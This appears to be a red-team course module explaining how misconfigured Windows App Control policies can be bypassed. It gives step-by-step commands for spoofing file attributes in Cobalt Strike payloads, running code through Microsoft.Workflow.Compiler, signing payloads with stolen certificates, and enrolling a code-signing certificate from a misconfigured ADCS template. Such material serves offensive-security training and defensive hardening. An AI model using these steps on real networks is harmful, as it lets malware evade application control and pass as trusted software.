# Policy Misconfigurations

Because App Control is an official security boundary, any bypasses in the technology are serviceable by Microsoft.  These bypasses, if any are known, have about the same shelf-life as other vulnerabilities in Windows and therefore cannot be relied on.  The most viable way to bypass app control is through misconfigurations or "gaps" in the policies deployed by admins.

## Audit-only policies

It may sound daft, but you may find base policies that have been deployed in audit mode, rather than enforce mode.  Microsoft recommend running app control policies in audit mode first - in order to assess the potential business impact of the rules - before switching them to enforce mode.  This is to minimize the likelihood of critical business applications being blocked unnecessarily.

You could find that an organization is still running their policies in audit mode, so although your activity will probably be logged and (presumably) seen at some point, you won't be prevented from executing applications or scripts.

The official Microsoft policy authoring tools also create new policy files in audit mode by default, and an admin must explicitly change them to enforce mode.  This is easy to forget, so you could find instances where policies have been mistakenly deployed in audit mode instead of enforced.

## File attributes

File rules can be built based on the attributes of a file, rather than its absolute path or hash.  This allows any application to execute, regardless of its location, as long as the file attributes match the rule.  You may see these added for application installers, or portable applications that don't have a static installation location.

```xml
<FileRules>
  <Allow ID="ID_ALLOW_A_1" FriendlyName="Allow 7Zip installer" FileName="7zipInstall.exe" ProductName="7-Zip"/>
</FileRules>
```

The rule above will allow an application to run if the _OriginalFileName_ attribute is "7zipInstall.exe" and the _ProductName_ is "7-Zip".

![image](image removed)

This is a weak rule because anybody can compile an arbitrary binary with these matching attributes.  We can even modify `resource.rc` in the Artifact Kit so that all the binary payloads built by Cobalt Strike has these attributes.  The default properties are as follows:

```
#define VER_FILEVERSION             10,0,19041,1266
#define VER_FILEVERSION_STR         "10,0,19041,1266\0"

#define VER_PRODUCTVERSION          10,0,19041,1266
#define VER_PRODUCTVERSION_STR      "10,0,19041,1266\0"

BEGIN
    BLOCK "StringFileInfo"
    BEGIN
        BLOCK "040904B0"
        BEGIN
            VALUE "CompanyName", "Microsoft Corporation"
            VALUE "FileDescription", "Windows Explorer"
            VALUE "FileVersion", "10.0.19041.1266 (WinBuild.160101.0800)"
            VALUE "InternalName", "explorer"
            VALUE "LegalCopyright", "\xA9 Microsoft Corporation. All rights reserved."
            VALUE "OriginalFilename", "EXPLORER.EXE"
            VALUE "ProductName", "Microsoft\xAE Windows\xAE Operating System"
            VALUE "ProductVersion", "10.0.19041.1266"
        END
    END
    BLOCK "VarFileInfo"
    BEGIN
        VALUE "Translation", 0x409, 1266
    END
END

//IDI_ICON1               ICON                    "src-main/icon.ico"
```

Simply change _OriginalFilename_ and _ProductName_ to the required values (you can also change the others to match a legitimate 7Zip installer file), for example:

```
#define VER_FILEVERSION             25,0,0,1
#define VER_FILEVERSION_STR         "25,0,0,1\0"

#define VER_PRODUCTVERSION          25,0,0,1
#define VER_PRODUCTVERSION_STR      "25,0,0,1\0"

BEGIN
    BLOCK "StringFileInfo"
    BEGIN
        BLOCK "040904B0"
        BEGIN
            VALUE "CompanyName", "Igor Pavlov"
            VALUE "FileDescription", "7-Zip Installer"
            VALUE "FileVersion", "25.1.0.0"
            VALUE "InternalName", "7-Zip"
            VALUE "LegalCopyright", "Copyright (c) 1999-2025 Igor Pavlov"
            VALUE "OriginalFilename", "7zipInstall.exe"
            VALUE "ProductName", "7-Zip"
            VALUE "ProductVersion", "25.01"
        END
    END
    BLOCK "VarFileInfo"
    BEGIN
        VALUE "Translation", 0x409, 1266
    END
END

IDI_ICON1               ICON                    "src-main/7zip.ico"
```

Build the kit and load the Aggressor script into Cobalt Strike.

```
$ ./build.sh mailslot HeapAlloc 344564 0 true false none /mnt/c/Tools/cobaltstrike/artifacts
```

Then generate a new executable payload and it will have the required file attributes to bypass this rule.

![image](image removed)

## Path wildcards

Admins can attempt to whitelist entire directories, e.g. `%OSDRIVE%\App-V\*`, but the applicability of such a rule is a little nuanced.

App Control performs a "writability check" at runtime to see if there are any file permissions that allow principals outside of a pre-defined list to write/modify the directory or file.  If they can, execution will be denied despite the allow rule being in place.

App Control considers the following list of SIDs to be that of an admin:

- S-1-3-0 (Creator Owner ID)
- S-1-5-18 (LocalSystem)
- S-1-5-19 (LocalService)
- S-1-5-20 (NetworkService)
- S-1-5-32-544 (Administrators)
- S-1-5-32-549 (Server Operators)
- S-1-5-32-550 (Print Operators)
- S-1-5-32-551 (Backup Operators)
- S-1-5-32-577 (RDS Management Servers)
- S-1-5-32-559 (Performance Log Users)
- S-1-5-32-568 (IIS_IUSRS)
- S-1-15-2-95739096-486727260-2033287795-3853587803-1685597119-444378811-2746676523
- S-1-15-2-1430448594-2639229838-973813799-439329657-1197984847-4069167804-1277922394

Execution will always be denied if the directory allows write access to any other SID.  However, App Control can still be bypassed in this scenario if the attacker has control over a principal that is a member of a group in the list above (e.g. a local administrator).  However, if **Runtime FilePath Rule Protection** is disabled in the policy, standard users can also bypass App Control if they have write access to the whitelisted directory.

## Living Off The Land

As with bypassing AppLocker, there are multiple signed and trusted Windows applications that allow attackers to bypass App Control by executing arbitrary untrusted code through them.  The [UltimateWDACBypassList](https://github.com/bohops/UltimateWDACBypassList) by [Jimmy Bayne](https://x.com/bohops) provides links to resources that describe how lots of different native applications can be used for this purpose.

Compilation tools that are bundled with the .NET Framework are popular to use because they allow for dynamic code execution at runtime.  For example, `Microsoft.Workflow.Compiler` is included in all Windows builds by default and allows attackers to execute arbitrary C# code from a XOML file.

First, create an XML file containing compiler arguments:

```xml
<?xml version="1.0" encoding="utf-8"?>
    <CompilerInput xmlns:i="http://www.w3.org/2001/XMLSchema-instance" xmlns="http://schemas.datacontract.org/2004/07/Microsoft.Workflow.Compiler">
        <files xmlns:d2p1="http://schemas.microsoft.com/2003/10/Serialization/Arrays">
            <d2p1:string>pwn.xoml</d2p1:string>
        </files>
        <parameters xmlns:d2p1="http://schemas.datacontract.org/2004/07/System.Workflow.ComponentModel.Compiler">
            <assemblyNames xmlns:d3p1="http://schemas.microsoft.com/2003/10/Serialization/Arrays" xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
            <compilerOptions i:nil="true" xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
            <coreAssemblyFileName xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler"></coreAssemblyFileName>
            <embeddedResources xmlns:d3p1="http://schemas.microsoft.com/2003/10/Serialization/Arrays" xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
            <evidence xmlns:d3p1="http://schemas.datacontract.org/2004/07/System.Security.Policy" i:nil="true" xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
            <generateExecutable xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler">false</generateExecutable>
            <generateInMemory xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler">true</generateInMemory>
            <includeDebugInformation xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler">false</includeDebugInformation>
            <linkedResources xmlns:d3p1="http://schemas.microsoft.com/2003/10/Serialization/Arrays" xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
            <mainClass i:nil="true" xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
            <outputName xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
            <tempFiles i:nil="true" xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
            <treatWarningsAsErrors xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler">false</treatWarningsAsErrors>
            <warningLevel xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler">-1</warningLevel>
            <win32Resource i:nil="true" xmlns="http://schemas.datacontract.org/2004/07/System.CodeDom.Compiler" />
                <d2p1:checkTypes>false</d2p1:checkTypes>
                <d2p1:compileWithNoCode>false</d2p1:compileWithNoCode>
                <d2p1:compilerOptions i:nil="true" />
                <d2p1:generateCCU>false</d2p1:generateCCU>
                <d2p1:languageToUse>CSharp</d2p1:languageToUse>
                <d2p1:libraryPaths xmlns:d3p1="http://schemas.microsoft.com/2003/10/Serialization/Arrays" i:nil="true" />
                <d2p1:localAssembly xmlns:d3p1="http://schemas.datacontract.org/2004/07/System.Reflection" i:nil="true" />
                <d2p1:mtInfo i:nil="true" />
                <d2p1:userCodeCCUs xmlns:d3p1="http://schemas.datacontract.org/2004/07/System.CodeDom" i:nil="true" />
        </parameters>
    </CompilerInput>
```

test.xml

Then add the desired C# code into the XOML file.

```xml
<SequentialWorkflowActivity x:Class="Workflow" x:Name="Workflow"
	xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
	xmlns="http://schemas.microsoft.com/winfx/2006/xaml/workflow">
	<CodeActivity x:Name="CodeActivity" />
	<x:Code>
		<![CDATA[
    public class Test : SequentialWorkflowActivity
    {
        public Test()
        {
            Console.WriteLine("Hello World");
        }
    }
    ]]>
	</x:Code>
</SequentialWorkflowActivity>
```

pwn.xoml

Then run _Microsoft.Workflow.Compiler.exe_ to execute the C# code.

```
C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe test.xml output.xml
Hello World
```

Even though bypasses such as this and MSBuild, etc, are easy to perform, they do not work when **Dynamic Code Security** is enabled in the policy.

### Electron

A relatively new technique involves hijacking signed Electron applications to execute arbitrary JavaScript code, which has formed the basis of an entire C2 platform [published](https://www.ibm.com/think/x-force/bypassing-windows-defender-application-control-loki-c2) by [Bobby Cooke](https://x.com/0xBoku) called [Loki](https://github.com/boku7/Loki).  Electron apps use web technologies, such as HTML, CSS and JavaScript, via the Chromium browser engine and the Node.js runtime environment to effectively present web apps as desktop apps.  An Electron app reads JavaScript files at runtime, interprets their code and executes them within the Electron process; and because Electron is design to run desktop apps, there are lots of APIs available to interact with the local system, such as the file system and processes, etc.

Many Electron apps such as Teams, VS Code, GitHub Desktop, etc are not built with ASAR integrity checking, which means their accompanying JavaScript files can be modified with backdoored versions.  This allows attackers to achieve code execution through these signed, trusted apps.

## Trusted CAs

Organizations that develop their own in-house LOB applications may opt to sign them with code-signing certificates issued from a trusted CA - either their own CA, or a 3rd party that they purchase certificates from.

You may see these rules in one of two formats - one with a CertPublisher entry, and one without.

```xml
<Signers>
  <Signer Name="Signer 1" ID="ID_SIGNER_S_0001">
    <CertRoot Type="TBS" Value="D3D6E1BFF66C74E2244B707C93F1BED794E1BC420F4F7E6C1EC92290B99A658C"/>
    <CertPublisher Value="CONTOSO Signing Certificate"/>
  </Signer>
</Signers>
```

With CertPublisher

```xml
<Signer Name="Signer 1" ID="ID_SIGNER_S_0001">
  <CertRoot Type="TBS" Value="772041DBF379E355C44DE6691145D95C0D1D10A88542848D1A1D283CC2C980E2"/>
</Signer>
```

Without CertPublisher

Every certificate contains a field called _tbsCertificate_, which is essentially a small structure containing the certificate's subject name, issuer names, and a few other bits of information.  The "TBS" value in the _CertRoot_ property of the CIP rule is just a SHA256 hash of this field from a trusted certificate.

When you see a rule with CertRoot & CertPublisher, then you know that it's tied to the CA's own certificate.  This means that any code-signing certificate issued by the CA will be trusted as long as the common name matches that of the CertPublisher.  However, if you only see CertRoot (without CertPublisher), then the rule is tied to a specific code-signing certificate that has been issued, and only applications signed by this one specific certificate will be trusted.

If you happen to find that code-signing certificate on disk somewhere, then you may be able to sign an arbitrary application via _signtool.exe_ from the Windows SDK.  However, this would also require you to discover the certificate's export password.

```
C:\Users\Attacker>"C:\Program Files (x86)\Windows Kits\10\bin\10.0.26100.0\x64\signtool.exe" sign /f .\Desktop\signing-cert.pfx /p "pass123" /fd SHA256 C:\Payloads\http_x64.exe
Done Adding Additional Store
Successfully signed: C:\Payloads\http_x64.exe
```

![image](image removed)

If the policy allows any code-signing certificate from a CA, another potential option is to submit a CSR (certificate signing request) directly to obtain your own code-signing certificate.  This certificate can then be plugged into Cobalt Strike so that it can automatically sign its binary payloads.  However, this would require you to be in control of a principal that has enroll rights on the template (assuming an in-house ADCS setup).

You can enumerate ADCS infrastructure using 3rd party tools like Certify, or native tools like _certutil.exe_.  For example, use `certutil -template` to dump out information on the published templates, including their DACL:

```
>certutil -template
...
Template[7]:
  TemplatePropCommonName = ContosoCodeSigning
  TemplatePropFriendlyName = Contoso Code Signing
  TemplatePropSecurityDescriptor = O:S-1-5-21-773600054-2680648724-1199926119-500G:S-1-5-21-773600054-2680648724-1199926119-519D:PAI(OA;;CR;0e10c968-78fb-11d2-90d4-00c04f79dc55;;DU)(OA;;RPWPCR;0e10c968-78fb-11d2-90d4-00c04f79dc55;;DA)(OA;;RPWPCR;0e10c968-78fb-11d2-90d4-00c04f79dc55;;S-1-5-21-773600054-2680648724-1199926119-519)(A;;LCRPRC;;;DU)(A;;CCDCLCSWRPWPDTLOSDRCWDWO;;;DA)(A;;CCDCLCSWRPWPDTLOSDRCWDWO;;;S-1-5-21-773600054-2680648724-1199926119-519)(A;;CCDCLCSWRPWPDTLOSDRCWDWO;;;S-1-5-21-773600054-2680648724-1199926119-500)(A;;LCRPLORC;;;AU)

    Allow Enroll        CONTOSO\Domain Users
    Allow Enroll        CONTOSO\Domain Admins
    Allow Enroll        CONTOSO\Enterprise Admins
    Allow Read  CONTOSO\Domain Users
    Allow Full Control  CONTOSO\Domain Admins
    Allow Full Control  CONTOSO\Enterprise Admins
    Allow Full Control  CONTOSO\Administrator
    Allow Read  NT AUTHORITY\Authenticated Users
```

This output shows a custom code signing template where all Domain Users have enroll rights.  `certutil -TemplateCAs` can then be used to determine which CA(s) publish that template.

```
>certutil -TemplateCAs ContosoCodeSigning
lon-cs-1.contoso.com\sub-ca
```

Next, create a Java keystore on the team server.

```
attacker@ubuntu:/opt/cobaltstrike$ keytool -genkey -alias server -keyalg RSA -keysize 2048 -storetype jks -keystore keystore.jks -dname "CN=CONTOSO Signing Certificate"
Enter keystore password: password
```

Then generate a CSR.

```
attacker@ubuntu:~$ keytool -certreq -alias server -file csr.req -keystore keystore.jks
Enter keystore password: password
```

This CSR needs to be submitted to the relevant CA.  We need to ensure we save the full certificate chain, as this is required.

```
>certreq -submit -config "lon-cs-1.contoso.com\sub-ca" -attrib "CertificateTemplate:ContosoCodeSigning" csr.req cert.cer fullchain.p7b
```

Copy the full certificate chain back to the team server and import it into the keystore.

```
attacker@ubuntu:~$ cp /opt/pwnlift/Uploads/fullchain.p7b .
attacker@ubuntu:~$ keytool -import -trustcacerts -alias server -file fullchain.p7b -keystore keystore.jks
Enter keystore password:

...

... is not trusted. Install reply anyway? [no]: yes
Certificate reply was installed in keystore
```

Now move the keystore into the same directory as the C2 profile.

```
attacker@ubuntu:~$ mv /home/attacker/keystore.jks /opt/cobaltstrike/profiles/
```

And finally, modify the C2 profile to use the keystore.  This is done via a global `code-signer` block.

```
code-signer {
    set keystore "keystore.jks";
    set password "password";
    set alias "server";
}
```

After restarting the team server, you'll be able to tick the code signing button when generating new payloads.

![image](image removed)
